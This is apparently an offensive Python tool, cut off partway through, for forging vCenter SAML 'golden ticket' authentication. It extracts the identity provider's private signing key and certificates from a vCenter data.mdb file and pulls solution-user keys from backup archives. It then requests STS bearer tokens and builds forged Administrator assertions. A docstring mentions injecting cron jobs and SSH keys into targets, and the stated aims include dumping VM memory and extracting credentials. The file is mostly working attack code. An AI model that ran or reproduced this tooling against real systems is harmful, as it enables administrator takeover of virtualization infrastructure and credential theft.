#!/usr/bin/env python3
"""rent-a-vcenter — vCenter SAML golden ticket: session cookie, VM memory dump, credential extraction."""

import argparse
import base64
import hashlib
import mmap
import os
import random
import re
import shutil
import signal
import socket
import ssl
import subprocess
import sys
import tarfile
import tempfile
import threading
import time
import urllib.parse
import warnings
import zlib
from datetime import datetime, timezone, timedelta
from pathlib import Path

warnings.filterwarnings('ignore', category=DeprecationWarning)


def _need(pkg, pip_name=None, attr=None):
    try:
        import importlib
        mod = importlib.import_module(pkg)
        return getattr(mod, attr) if attr else mod
    except ImportError:
        sys.exit(f'[-] Missing dependency: pip install {pip_name or pkg}')


def _check_dependencies(args):
    """Verify all required dependencies BEFORE touching any target.

    Prevents the tool from modifying a target (injecting cron jobs, SSH keys)
    when it can't finish the job due to missing packages.
    """
    import importlib
    missing = []
    for pkg, pip_name in [
        ('requests', 'requests'),
        ('lxml', 'lxml'),
        ('cryptography', 'cryptography'),
        ('signxml', 'signxml'),
    ]:
        try:
            importlib.import_module(pkg)
        except ImportError:
            missing.append(f'pip install {pip_name}')

    if not args.local_path and not getattr(args, 'cve', False):
        try:
            importlib.import_module('impacket')
        except ImportError:
            missing.append('pip install impacket')

    if getattr(args, 'cve', False) and getattr(args, 'ssh', False):
        for tool in ('ssh', 'scp'):
            if not shutil.which(tool):
                missing.append(f'{tool} not found in PATH')

    if missing:
        print('[-] Missing dependencies — install before running:')
        for m in missing:
            print(f'    {m}')
        sys.exit(1)

    if not (shutil.which('vmkatz') or shutil.which('vol')
            or shutil.which('vol3') or shutil.which('volatility3')):
        print('[!] Warning: no credential extractor found (vmkatz/volatility3)')
        print('    Run install.sh or: pip install volatility3')


# ─── SAML template (for UI endpoint: /ui/saml/websso/sso) ─────────────────────

SAML_TEMPLATE = r"""<?xml version="1.0" encoding="UTF-8"?>
<saml2p:Response xmlns:saml2p="urn:oasis:names:tc:SAML:2.0:protocol"
    Destination="https://$VCENTER_IP/ui/saml/websso/sso"
    ID="_eec012f2ebbc1f420f3dd0961b7f4eea"
    InResponseTo="$ID"
    IssueInstant="$ISSUEINSTANT"
    Version="2.0">
  <saml2:Issuer xmlns:saml2="urn:oasis:names:tc:SAML:2.0:assertion"
      >https://$VCENTER/websso/SAML2/Metadata/$DOMAIN</saml2:Issuer>
  <saml2p:Status>
    <saml2p:StatusCode Value="urn:oasis:names:tc:SAML:2.0:status:Success"/>
    <saml2p:StatusMessage>Request successful</saml2p:StatusMessage>
  </saml2p:Status>
  <saml2:Assertion xmlns:saml2="urn:oasis:names:tc:SAML:2.0:assertion"
      xmlns:xsd="http://www.w3.org/2001/XMLSchema"
      xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
      ID="_91c01d7c-5297-4e53-9763-5ef482cb6184"
      IssueInstant="$ISSUEINSTANT"
      Version="2.0">
    <saml2:Issuer Format="urn:oasis:names:tc:SAML:2.0:nameid-format:entity"
        >https://$VCENTER/websso/SAML2/Metadata/$DOMAIN</saml2:Issuer>
    <ds:Signature xmlns:ds="http://www.w3.org/2000/09/xmldsig#" Id="placeholder"/>
    <saml2:Subject>
      <saml2:NameID Format="http://schemas.xmlsoap.org/claims/UPN"
          >Administrator@$DOMAIN_UPPER</saml2:NameID>
      <saml2:SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">
        <saml2:SubjectConfirmationData
            InResponseTo="$ID"
            NotOnOrAfter="$NOT_AFTER"
            Recipient="https://$VCENTER/ui/saml/websso/sso"/>
      </saml2:SubjectConfirmation>
    </saml2:Subject>
    <saml2:Conditions NotBefore="$NOT_BEFORE" NotOnOrAfter="$NOT_AFTER">
      <saml2:ProxyRestriction Count="10"/>
      <saml2:Condition xmlns:rsa="http://www.rsa.com/names/2009/12/std-ext/SAML2.0" Count="10" xsi:type="rsa:RenewRestrictionType"/>
      <saml2:AudienceRestriction>
        <saml2:Audience>https://$VCENTER/ui/saml/websso/metadata</saml2:Audience>
      </saml2:AudienceRestriction>
    </saml2:Conditions>
    <saml2:AuthnStatement AuthnInstant="$ISSUEINSTANT"
        SessionIndex="_50082907a3b0a5fd4f0b6ea5299cf2ea"
        SessionNotOnOrAfter="$NOT_AFTER">
      <saml2:AuthnContext>
        <saml2:AuthnContextClassRef
            >urn:oasis:names:tc:SAML:2.0:ac:classes:PasswordProtectedTransport</saml2:AuthnContextClassRef>
      </saml2:AuthnContext>
    </saml2:AuthnStatement>
    <saml2:AttributeStatement>
      <saml2:Attribute FriendlyName="userPrincipalName"
          Name="http://schemas.xmlsoap.org/claims/UPN"
          NameFormat="urn:oasis:names:tc:SAML:2.0:attrname-format:uri">
        <saml2:AttributeValue xsi:type="xsd:string">Administrator@$DOMAIN_UPPER</saml2:AttributeValue>
      </saml2:Attribute>
      <saml2:Attribute FriendlyName="Groups"
          Name="http://rsa.com/schemas/attr-names/2009/01/GroupIdentity"
          NameFormat="urn:oasis:names:tc:SAML:2.0:attrname-format:uri">
        <saml2:AttributeValue xsi:type="xsd:string">$DOMAIN\Users</saml2:AttributeValue>
        <saml2:AttributeValue xsi:type="xsd:string">$DOMAIN\Administrators</saml2:AttributeValue>
        <saml2:AttributeValue xsi:type="xsd:string">$DOMAIN\CAAdmins</saml2:AttributeValue>
        <saml2:AttributeValue xsi:type="xsd:string">$DOMAIN\ComponentManager.Administrators</saml2:AttributeValue>
        <saml2:AttributeValue xsi:type="xsd:string">$DOMAIN\SystemConfiguration.BashShellAdministrators</saml2:AttributeValue>
        <saml2:AttributeValue xsi:type="xsd:string">$DOMAIN\SystemConfiguration.Administrators</saml2:AttributeValue>
        <saml2:AttributeValue xsi:type="xsd:string">$DOMAIN\LicenseService.Administrators</saml2:AttributeValue>
        <saml2:AttributeValue xsi:type="xsd:string">$DOMAIN\Everyone</saml2:AttributeValue>
      </saml2:Attribute>
      <saml2:Attribute FriendlyName="Subject Type"
          Name="http://vmware.com/schemas/attr-names/2011/07/isSolution"
          NameFormat="urn:oasis:names:tc:SAML:2.0:attrname-format:uri">
        <saml2:AttributeValue xsi:type="xsd:string">false</saml2:AttributeValue>
      </saml2:Attribute>
      <saml2:Attribute FriendlyName="givenName"
          Name="http://schemas.xmlsoap.org/ws/2005/05/identity/claims/givenname"
          NameFormat="urn:oasis:names:tc:SAML:2.0:attrname-format:uri">
        <saml2:AttributeValue xsi:type="xsd:string">Administrator</saml2:AttributeValue>
      </saml2:Attribute>
      <saml2:Attribute FriendlyName="surname"
          Name="http://schemas.xmlsoap.org/ws/2005/05/identity/claims/surname"
          NameFormat="urn:oasis:names:tc:SAML:2.0:attrname-format:uri">
        <saml2:AttributeValue xsi:type="xsd:string">$DOMAIN</saml2:AttributeValue>
      </saml2:Attribute>
    </saml2:AttributeStatement>
  </saml2:Assertion>
</saml2p:Response>"""


# ─── MmapStream ────────────────────────────────────────────────────────────────
# Fast mmap-backed replacement for bitstring.ConstBitStream.
# All positions are in BITS (matching the bitstring API) but every operation
# is byte-aligned so mmap.find() runs in C.

class MmapStream:
    def __init__(self, mm):
        self._mm = mm
        self._byte_pos = 0

    @property
    def pos(self):
        return self._byte_pos * 8

    @pos.setter
    def pos(self, bit_pos):
        self._byte_pos = bit_pos // 8

    def findall(self, pattern, bytealigned=True):
        if isinstance(pattern, str):
            pattern = bytes.fromhex(pattern.replace('0x', '').replace('0X', ''))
        pos = 0
        while True:
            idx = self._mm.find(pattern, pos)
            if idx == -1:
                break
            yield idx * 8
            pos = idx + 1

    def read(self, fmt):
        if fmt.startswith('bytes:'):
            n = int(fmt[6:])
        else:
            raise ValueError(f'Unsupported MmapStream format: {fmt!r}')
        data = self._mm[self._byte_pos:self._byte_pos + n]
        self._byte_pos += n
        return data

    def readto(self, pattern, bytealigned=True):
        if isinstance(pattern, str):
            pat = bytes.fromhex(pattern.replace('0x', '').replace('0X', ''))
        else:
            pat = pattern
        idx = self._mm.find(pat, self._byte_pos)
        if idx == -1:
            raise ValueError(f'Pattern {pattern!r} not found')
        end = idx + len(pat)
        data = self._mm[self._byte_pos:end]
        self._byte_pos = end
        return data


# ─── Certificate / key extraction from data.mdb ────────────────────────────────

# AlgorithmIdentifier SEQUENCE for rsaEncryption OID, constant across all RSA key sizes.
# In a PKCS#8 PrivateKeyInfo this always starts at byte offset +7 from the outer SEQUENCE:
#   [+0]  30 82 XX XX  = outer SEQUENCE (variable length)
#   [+4]  02 01 00     = version = 0
#   [+7]  30 0d 06 09 2a 86 48 86 f7 0d 01 01 01 05 00  ← this pattern
# LMDB stores a 4-byte record header immediately before the PKCS#8 DER:
#   00 01 [total_high] [total_low]  (total = full DER byte count including the 30 82 header)
_IDP_CERT_FLAG = b'\x30\x0d\x06\x09\x2a\x86\x48\x86\xf7\x0d\x01\x01\x01\x05\x00'
_IDP_CERT_FLAG_OFFSET = 7   # bytes from PKCS#8 SEQUENCE start to _IDP_CERT_FLAG
_CERT1_FLAG_UC = b'CN=TrustedCertChain-1,CN=TrustedCertificateChains,'
_CERT1_FLAG_LC = b'cn=TrustedCertChain-1,cn=TrustedCertificateChains,'
_CERT2_FLAG    = b'\x01\x00\x12TrustedCertChain-1'
_NOT_IT        = [b'Engineering', b'California', b'object']


def _pem(der: bytes, kind='CERTIFICATE') -> str:
    b64 = base64.encodebytes(der).decode().rstrip()
    return f'-----BEGIN {kind}-----\n{b64}\n-----END {kind}-----'


def _valid_pem(pem: str) -> bool:
    lines = pem.splitlines()
    return len(lines) > 2 and lines[1].startswith('MI')


def _load_der_cert(raw: bytes) -> bool:
    try:
        from cryptography.x509 import load_der_x509_certificate
        load_der_x509_certificate(raw)
        return True
    except Exception:
        return False


def extract_idp_key(stream: MmapStream, verbose=False) -> str:
    for bit_pos in stream.findall(_IDP_CERT_FLAG):
        # Compute byte offsets relative to the found AlgorithmIdentifier pattern:
        #   PKCS#8 SEQUENCE starts _IDP_CERT_FLAG_OFFSET bytes before the pattern
        #   LMDB record header (4 bytes: \x00\x01 total_high total_low) is 4 bytes before SEQUENCE
        pkcs8_bit = bit_pos - _IDP_CERT_FLAG_OFFSET * 8
        lmdb_bit  = pkcs8_bit - 4 * 8

        stream.pos = lmdb_bit
        marker = stream.read('bytes:2')
        if marker != b'\x00\x01':
            continue

        total_high = stream.read('bytes:1')[0]
        total_low  = stream.read('bytes:1')[0]
        total_size = (total_high << 8) | total_low

        # Sanity: RSA PKCS#8 for 1024–8192-bit keys spans ~640–4100 bytes
        if not (640 <= total_size <= 4200):
            continue

        key_bytes = stream.read(f'bytes:{total_size}')
        if len(key_bytes) != total_size:
            continue
        if key_bytes[:2] != b'\x30\x82':
            continue
        if any(bad in key_bytes for bad in _NOT_IT):
            continue
        pem = _pem(key_bytes, 'PRIVATE KEY')
        if not _valid_pem(pem):
            continue
        return pem
    sys.exit('[-] IdP signing key not found in data.mdb')


def _parse_domain_from_cn(cn: str) -> str:
    parts = [p[3:] for p in cn.split(',') if p.strip().lower().startswith('dc=')]
    domain = '.'.join(parts).strip()
    return ''.join(c for c in domain if c.isprintable())


def extract_cert1(stream: MmapStream, verbose=False):
    flags = list(stream.findall(_CERT1_FLAG_UC)) or list(stream.findall(_CERT1_FLAG_LC))
    if not flags:
        sys.exit('[-] TrustedCertChain-1 marker not found in data.mdb')

    for bit_pos in flags:
        stream.pos = bit_pos
        try:
            cn_end = stream.readto('0x000013')
        except ValueError:
            continue
        cn_end_pos = stream.pos
        stream.pos = bit_pos
        cn_len = (cn_end_pos - bit_pos - 8) // 8
        cn = stream.read(f'bytes:{cn_len}').decode(errors='replace')
        domain = _parse_domain_from_cn(cn)
        if not domain:
            continue
        if verbose:
            print(f'[v] Domain: {domain}  CN: {cn}')

        stream.readto('0x0002')
        size = int(stream.read('bytes:2').hex(), 16)
        cert_bytes = stream.read(f'bytes:{size}')
        if b'ssoserverSign' not in cert_bytes:
            continue
        pem = _pem(cert_bytes)
        if not _valid_pem(pem):
            continue
        return pem, domain

    sys.exit('[-] Could not extract ssoserverSign cert from data.mdb')


def extract_cert2(stream: MmapStream, verbose=False) -> str:
    mm = stream._mm
    # Build search windows: current stream pos (right after cert1) + 10KB before each marker
    search_starts = [stream._byte_pos]
    for m_bits in stream.findall(_CERT2_FLAG):
        s = m_bits // 8 - 10240
        if s >= 0:
            search_starts.append(s)

    for start in search_starts:
        pos = start
        limit = start + 256 * 1024
        while pos < min(limit, len(mm) - 4):
            idx = mm.find(b'\x30\x82', pos)
            if idx == -1 or idx >= limit:
                break
            total = 4 + (mm[idx + 2] << 8 | mm[idx + 3])
            if not 400 <= total <= 4096:
                pos = idx + 1
                continue
            cert_bytes = mm[idx:idx + total]
            if b'ssoserverSign' in cert_bytes:
                pos = idx + 1
                continue
            if not _load_der_cert(cert_bytes):
                pos = idx + 1
                continue
            pem = _pem(cert_bytes)
            if not _valid_pem(pem):
                pos = idx + 1
                continue
            return pem

    return None


def certs_from_mdb(mdb_path: Path, verbose=False):
    """Open data.mdb and return (idp_key_pem, cert1_pem, cert2_pem, domain)."""
    with open(mdb_path, 'rb') as fh:
        mm = mmap.mmap(fh.fileno(), 0, access=mmap.ACCESS_READ)
        stream = MmapStream(mm)
        key_pem   = extract_idp_key(stream, verbose)
        cert1_pem, domain = extract_cert1(stream, verbose)
        cert2_pem = extract_cert2(stream, verbose)
        mm.close()
    return key_pem, cert1_pem, cert2_pem, domain


def _bruteforce_certs_from_mdb(mdb_path: Path, verbose=False):
    """Fallback: scan all DER structures in data.mdb to find SAML signing key+certs."""
    from cryptography.x509 import load_der_x509_certificate
    from cryptography.hazmat.primitives.serialization import (
        load_der_private_key, Encoding, PublicFormat,
    )
    import base64

    with open(mdb_path, 'rb') as fh:
        data = fh.read()

    # Find IdP private keys (PKCS#8 RSA)
    flag = b'\x30\x0d\x06\x09\x2a\x86\x48\x86\xf7\x0d\x01\x01\x01\x05\x00'
    keys = []
    pos = 0
    while True:
        idx = data.find(flag, pos)
        if idx == -1:
            break
        pkcs8_start = idx - 7
        if pkcs8_start >= 4 and data[pkcs8_start - 4:pkcs8_start - 2] == b'\x00\x01':
            sz = (data[pkcs8_start - 2] << 8) | data[pkcs8_start - 1]
            if 640 <= sz <= 4200 and data[pkcs8_start:pkcs8_start + 2] == b'\x30\x82':
                kb = data[pkcs8_start:pkcs8_start + sz]
                try:
                    load_der_private_key(kb, None)
                    pem = '-----BEGIN PRIVATE KEY-----\n' + base64.encodebytes(kb).decode() + '-----END PRIVATE KEY-----'
                    keys.append(pem)
                except Exception:
                    pass
        pos = idx + 1

    # Find ssoserverSign certs
    saml_certs = []
    pos = 0
    while pos < len(data) - 4:
        idx = data.find(b'\x30\x82', pos)
        if idx == -1 or idx >= len(data) - 4:
            break
        total = 4 + (data[idx + 2] << 8 | data[idx + 3])
        if 300 <= total <= 4096:
            try:
                cert = load_der_x509_certificate(data[idx:idx + total])
                cn = cert.subject.rfc4514_string()
                if 'ssoserverSign' in cn:
                    pem = cert.public_bytes(Encoding.PEM).decode()
                    pub = cert.public_key().public_bytes(Encoding.PEM, PublicFormat.SubjectPublicKeyInfo)
                    saml_certs.append((pem, pub, cert.not_valid_after_utc))
            except Exception:
                pass
        pos = idx + 1

    if not keys or not saml_certs:
        sys.exit('[-] Brute-force scan failed: no IdP key or ssoserverSign cert found')

    # Match key to most recent cert
    best_key = None
    best_cert = None
    best_date = None
    for key_pem in keys:
        key_obj = load_der_private_key(
            base64.decodebytes(
                key_pem.replace('-----BEGIN PRIVATE KEY-----', '')
                .replace('-----END PRIVATE KEY-----', '').encode()
            ), None)
        key_pub = key_obj.public_key().public_bytes(Encoding.PEM, PublicFormat.SubjectPublicKeyInfo)
        for cert_pem, cert_pub, not_after in saml_certs:
            if key_pub == cert_pub:
                if best_date is None or not_after > best_date:
                    best_key = key_pem
                    best_cert = cert_pem
                    best_date = not_after

    if not best_key:
        sys.exit('[-] No matching key+cert pair found')

    # Find a non-ssoserverSign cert (cert2) near the matched one
    cert2_pem = None
    for cert_pem, cert_pub, _ in saml_certs:
        if cert_pem != best_cert:
            cert2_pem = cert_pem
            break

    # Extract domain from DN patterns
    domain = 'vsphere.local'
    for m in re.finditer(rb'dc=([a-zA-Z0-9_-]+),dc=([a-zA-Z0-9_-]+)', data):
        d = f'{m.group(1).decode()}.{m.group(2).decode()}'
        if 'vsphere' in d.lower():
            domain = d
            break

    if verbose:
        print(f'[v] Brute-force: key matched cert valid until {best_date}, domain={domain}')
    return best_key, best_cert, cert2_pem, domain


def extract_vcenter_fqdn_from_mdb(mdb_path: Path) -> str:
    try:
        with open(mdb_path, 'rb') as fh:
            mm = mmap.mmap(fh.fileno(), 0, access=mmap.ACCESS_READ)
            data = bytes(mm)
            mm.close()
        idx = data.find(b'/sts/STSService/')
        if idx > 20:
            # Walk backwards to find 'https://'
            start = data.rfind(b'https://', max(0, idx - 120), idx)
            if start >= 0:
                raw = data[start:idx + 80]
                url = raw.split(b'\x00')[0].split(b'\t')[0]
                m = re.search(rb'https://([A-Za-z0-9._-]+)/sts/STSService/', url)
                if m:
                    return m.group(1).decode()
    except Exception:
        pass
    return ''


def check_signing_cert_staleness(target: str, cert1_pem: str) -> bool:
    try:
        import requests as _req
        from cryptography.x509 import load_pem_x509_certificate, load_der_x509_certificate
        from cryptography.hazmat.primitives.serialization import Encoding, PublicFormat
        import base64 as _b64
        from lxml import etree as _ET

        local = load_pem_x509_certificate(cert1_pem.encode())
        local_pk = local.public_key().public_bytes(Encoding.PEM, PublicFormat.SubjectPublicKeyInfo)

        r = _req.get(f'https://{target}/websso/SAML2/Metadata/vsphere.local',
                     verify=False, timeout=8)
        if r.status_code != 200:
            return False

        root = _ET.fromstring(r.content)
        ns = {'md': 'urn:oasis:names:tc:SAML:2.0:metadata',
              'ds': 'http://www.w3.org/2000/09/xmldsig#'}
        for kd in root.findall('.//md:KeyDescriptor[@use="signing"]', ns):
            b64 = kd.findtext('.//ds:X509Certificate', namespaces=ns)
            if b64:
                der = _b64.b64decode(b64.strip())
                live = load_der_x509_certificate(der)
                live_pk = live.public_key().public_bytes(Encoding.PEM, PublicFormat.SubjectPublicKeyInfo)
                if live_pk != local_pk:
                    return True  # cert has been rotated
        return False
    except Exception:
        return False


# ─── Solution user credential extraction ───────────────────────────────────────

_SOL_KEY_PATH  = 'etc/vmware-vpx/ssl/vcsoluser.key'
_SOL_CERT_PATH = 'etc/vmware-vpx/ssl/vcsoluser.crt'


def _try_extract_sol_creds(arc_path: Path):
    """Try to pull vcsoluser key+cert from a single tar.gz. Returns (key, cert) PEM or (None, None)."""
    try:
        with tarfile.open(arc_path) as tf:
            # Normalize member names: strip leading './' so both './etc/...' and 'etc/...' match
            members = {m.name.lstrip('./'): m for m in tf.getmembers()}
            key_m  = members.get(_SOL_KEY_PATH)
            cert_m = members.get(_SOL_CERT_PATH)
            if key_m and cert_m:
                key_pem  = tf.extractfile(key_m).read().decode()
                cert_pem = tf.extractfile(cert_m).read().decode()
                return key_pem, cert_pem
    except Exception:
        pass
    return None, None


def resolve_solution_creds(paths: list, verbose=False):
    """
    Search for vcsoluser.key and vcsoluser.crt in:
      1. Loose files alongside data.mdb (backup-current/ style layout)
      2. config_files.tar.gz or other archives in the same directories
    Returns (key_pem, cert_pem) or (None, None).
    """
    dirs_checked = set()
    for p in paths:
        d = p.parent if p.is_file() else p
        if d in dirs_checked:
            continue
        dirs_checked.add(d)
        key_f  = d / 'vcsoluser.key'
        cert_f = d / 'vcsoluser.crt'
        if key_f.exists() and cert_f.exists():
            key_pem  = key_f.read_text()
            cert_pem = cert_f.read_text()
            return key_pem, cert_pem

    for p in paths:
        if p.suffix not in ('.gz', '.tgz'):
            continue
        key_pem, cert_pem = _try_extract_sol_creds(p)
        if key_pem:
            return key_pem, cert_pem

    return None, None


def _cert_subject_cn(cert_pem: str) -> str:
    try:
        from cryptography.x509 import load_pem_x509_certificate
        cert = load_pem_x509_certificate(cert_pem.encode())
        return cert.subject.rfc4514_string()
    except Exception:
        return '(unknown)'


# ─── WS-Trust / STS solution user authentication ───────────────────────────────

_WSS_SECEXT  = 'http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd'
_WSS_UTILITY = 'http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-utility-1.0.xsd'
_DS_NS       = 'http://www.w3.org/2000/09/xmldsig#'
_WST_NS      = 'http://docs.oasis-open.org/ws-sx/ws-trust/200512'
_SOAP_NS     = 'http://schemas.xmlsoap.org/soap/envelope/'
_VIM_NS      = 'urn:vim25'

_X509_ENC    = 'http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-soap-message-security-1.0#Base64Binary'
_X509_VTYPE  = 'http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-x509-token-profile-1.0#X509v3'


def _exc_c14n(elem) -> bytes:
    """Exclusive C14N of an lxml element."""
    etree = _need('lxml.etree', 'lxml')
    return etree.tostring(elem, method='c14n', exclusive=True, with_comments=False)


def _sha256_b64(data: bytes) -> str:
    return base64.b64encode(hashlib.sha256(data).digest()).decode()


def _build_wstrust_envelope(key_pem: str, cert_pem: str, domain: str) -> bytes:
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import padding as _pad
    from cryptography.x509 import load_pem_x509_certificate
    etree = _need('lxml.etree', 'lxml')

    now         = datetime.now(timezone.utc)
    ts_created  = now.strftime('%Y-%m-%dT%H:%M:%SZ')
    ts_expires  = (now + timedelta(minutes=5)).strftime('%Y-%m-%dT%H:%M:%SZ')
    tok_expires = (now + timedelta(hours=24)).strftime('%Y-%m-%dT%H:%M:%SZ')

    cert_obj     = load_pem_x509_certificate(cert_pem.encode())
    cert_der_b64 = base64.b64encode(
        cert_obj.public_bytes(serialization.Encoding.DER)).decode()

    # Build envelope with Timestamp + BinarySecurityToken but no Signature yet
    env_xml = (
        f'<soap:Envelope'
        f' xmlns:soap="{_SOAP_NS}"'
        f' xmlns:wsse="{_WSS_SECEXT}"'
        f' xmlns:wsu="{_WSS_UTILITY}"'
        f' xmlns:ds="{_DS_NS}"'
        f' xmlns:wst="{_WST_NS}">'
        f'<soap:Header>'
        f'<wsse:Security soap:mustUnderstand="1">'
        f'<wsu:Timestamp wsu:Id="ts-0">'
        f'<wsu:Created>{ts_created}</wsu:Created>'
        f'<wsu:Expires>{ts_expires}</wsu:Expires>'
        f'</wsu:Timestamp>'
        f'<wsse:BinarySecurityToken'
        f' EncodingType="{_X509_ENC}"'
        f' ValueType="{_X509_VTYPE}"'
        f' wsu:Id="bst-0">{cert_der_b64}</wsse:BinarySecurityToken>'
        f'</wsse:Security>'
        f'</soap:Header>'
        f'<soap:Body wsu:Id="body-0">'
        f'<wst:RequestSecurityToken>'
        f'<wst:TokenType>urn:oasis:names:tc:SAML:2.0:assertion</wst:TokenType>'
        f'<wst:RequestType>http://docs.oasis-open.org/ws-sx/ws-trust/200512/Issue</wst:RequestType>'
        f'<wst:KeyType>http://docs.oasis-open.org/ws-sx/ws-trust/200512/Bearer</wst:KeyType>'
        f'<wst:Lifetime>'
        f'<wsu:Created>{ts_created}</wsu:Created>'
        f'<wsu:Expires>{tok_expires}</wsu:Expires>'
        f'</wst:Lifetime>'
        f'<wst:Renewing Allow="false" OK="false"/>'
        f'<wst:Delegatable>true</wst:Delegatable>'
        f'</wst:RequestSecurityToken>'
        f'</soap:Body>'
        f'</soap:Envelope>'
    )

    root      = etree.fromstring(env_xml.encode())
    ts_elem   = root.find(f'.//{{{_WSS_UTILITY}}}Timestamp')
    body_elem = root.find(f'{{{_SOAP_NS}}}Body')

    ts_digest   = _sha256_b64(_exc_c14n(ts_elem))
    body_digest = _sha256_b64(_exc_c14n(body_elem))

    # Build SignedInfo as an XML *string* so lxml parses it with the explicit
    # "ds:" prefix — critical for exc-c14n to produce bytes that the STS can
    # verify.  If we used etree.Element(f'{{{_DS_NS}}}...') lxml would assign
    # an auto-prefix like "ns0:" whose c14n bytes differ from what the STS
    # produces for the same element after parsing the serialized document.
    si_xml = (
        f'<ds:SignedInfo xmlns:ds="{_DS_NS}">'
        f'<ds:CanonicalizationMethod Algorithm="http://www.w3.org/2001/10/xml-exc-c14n#"/>'
        f'<ds:SignatureMethod Algorithm="http://www.w3.org/2001/04/xmldsig-more#rsa-sha256"/>'
        f'<ds:Reference URI="#ts-0">'
        f'<ds:Transforms><ds:Transform Algorithm="http://www.w3.org/2001/10/xml-exc-c14n#"/></ds:Transforms>'
        f'<ds:DigestMethod Algorithm="http://www.w3.org/2001/04/xmlenc#sha256"/>'
        f'<ds:DigestValue>{ts_digest}</ds:DigestValue>'
        f'</ds:Reference>'
        f'<ds:Reference URI="#body-0">'
        f'<ds:Transforms><ds:Transform Algorithm="http://www.w3.org/2001/10/xml-exc-c14n#"/></ds:Transforms>'
        f'<ds:DigestMethod Algorithm="http://www.w3.org/2001/04/xmlenc#sha256"/>'
        f'<ds:DigestValue>{body_digest}</ds:DigestValue>'
        f'</ds:Reference>'
        f'</ds:SignedInfo>'
    )
    si      = etree.fromstring(si_xml.encode())
    si_c14n = _exc_c14n(si)
    priv    = serialization.load_pem_private_key(key_pem.encode(), password=None)
    sig_b64 = base64.b64encode(
        priv.sign(si_c14n, _pad.PKCS1v15(), hashes.SHA256())).decode()

    # Build the complete Signature block as a string (same prefix discipline)
    sig_xml = (
        f'<ds:Signature xmlns:ds="{_DS_NS}">'
        + si_xml
        + f'<ds:SignatureValue>{sig_b64}</ds:SignatureValue>'
        f'<ds:KeyInfo>'
        f'<wsse:SecurityTokenReference xmlns:wsse="{_WSS_SECEXT}">'
        f'<wsse:Reference URI="#bst-0" ValueType="{_X509_VTYPE}"/>'
        f'</wsse:SecurityTokenReference>'
        f'</ds:KeyInfo>'
        f'</ds:Signature>'
    )
    sig_elem = etree.fromstring(sig_xml.encode())
    security = root.find(f'.//{{{_WSS_SECEXT}}}Security')
    security.append(sig_elem)

    return etree.tostring(root, xml_declaration=True, encoding='UTF-8')


def sts_issue_bearer_token(target: str, key_pem: str, cert_pem: str,
                            domain: str, verbose=False, extra_urls=None) -> str:
    """
    Post a WS-Trust Issue request to the STS using the solution user certificate.
    Returns the SAML assertion XML string, or None on failure.
    """
    import requests as req
    req.packages.urllib3.disable_warnings()
    etree = _need('lxml.etree', 'lxml')

    body = _build_wstrust_envelope(key_pem, cert_pem, domain)

    for url in [
        f'https://{target}/sts/STSService/{domain}',
        f'https://{target}/sts/STSService',
    ] + (extra_urls or []):
        try:
            r = req.post(
                url,
                data=body,
                headers={
                    'Content-Type': 'text/xml; charset=UTF-8',
                    'SOAPAction': 'http://docs.oasis-open.org/ws-sx/ws-trust/200512/RST/Issue',
                },
                verify=False,
                timeout=20,
            )
            if verbose:
                print(f'[v] STS POST {url} → HTTP {r.status_code}')
            if r.status_code not in (200, 202):
                if verbose:
                    print(f'[v] STS response: {r.text[:500]}')
                continue

            root = etree.fromstring(r.content)
            # The SAML assertion is in RequestSecurityTokenResponse/RequestedSecurityToken
            ns = {'wst': _WST_NS, 'saml2': 'urn:oasis:names:tc:SAML:2.0:assertion'}
            assertion = root.find('.//saml2:Assertion', ns)
            if assertion is None:
                # try without namespace
                assertion = root.find('.//{urn:oasis:names:tc:SAML:2.0:assertion}Assertion')
            if assertion is not None:
                xml_str = etree.tostring(assertion, encoding='unicode')
                if verbose: print('[+] STS issued SAML bearer token')
                return xml_str

            if verbose:
                print(f'[v] STS response (no assertion found): {r.text[:800]}')
        except Exception as e:
            if verbose:
                print(f'[v] STS error ({url}): {e}')

    return None


_WST14_NS = 'http://docs.oasis-open.org/ws-sx/ws-trust/200802'


def _build_actas_inner_assertion(hostname: str, domain: str,
                                  idp_key_pem: str, idp_cert_pem: str,
                                  target_user: str = 'Administrator',
                                  holder_cert_pem: str = None) -> str:
    """
    Standalone signed SAML assertion for target_user — used as wst14:ActAs payload.

    Built as a Holder-of-Key assertion so the STS accepts it for delegation.
    The STS rejects bearer-token ActAs requests ("Cannot issue delegated bearer token")
    but accepts HoK assertions where the requesting party proves key possession via
    the outer WS-Security signature.

    holder_cert_pem: the solution user cert whose public key is embedded as the HoK
    confirmation key (must match the cert used to sign the outer WS-Trust envelope).
    """
    import uuid as _uuid
    import base64 as _b64
    from cryptography.x509 import load_pem_x509_certificate
    from cryptography.hazmat.primitives import serialization
    etree     = _need('lxml.etree', 'lxml')
    XMLSigner = _need('signxml', 'signxml', attr='XMLSigner')

    now       = datetime.now(timezone.utc)
    before    = (now - timedelta(minutes=5)).strftime('%Y-%m-%dT%H:%M:%S.000Z')
    after     = (now + timedelta(hours=1)).strftime('%Y-%m-%dT%H:%M:%S.000Z')
    now_s     = now.strftime('%Y-%m-%dT%H:%M:%S.000Z')
    assert_id = f'_{_uuid.uuid4().hex}'
    domain_up = domain.upper()
    upn       = f'{target_user}@{domain_up}'

    # Embed the holder's public key in the SubjectConfirmationData
    hok_key_info = ''
    if holder_cert_pem:
        cert_obj = load_pem_x509_certificate(holder_cert_pem.encode())
        cert_der_b64 = _b64.b64encode(
            cert_obj.public_bytes(serialization.Encoding.DER)).decode()
        hok_key_info = (
            f'<ds:KeyInfo xmlns:ds="http://www.w3.org/2000/09/xmldsig#">'
            f'<ds:X509Data>'
            f'<ds:X509Certificate>{cert_der_b64}</ds:X509Certificate>'
            f'</ds:X509Data>'
            f'</ds:KeyInfo>'
        )

    subj_conf_method = 'urn:oasis:names:tc:SAML:2.0:cm:holder-of-key'
    # HoK requires SubjectConfirmationData typed as KeyInfoConfirmationDataType
    subj_conf_data = (
        f'<saml2:SubjectConfirmationData'
        f' xmlns:saml2="urn:oasis:names:tc:SAML:2.0:assertion"'
        f' xsi:type="saml2:KeyInfoConfirmationDataType">'
        f'{hok_key_info}'
        f'</saml2:SubjectConfirmationData>'
    )

    xml = (
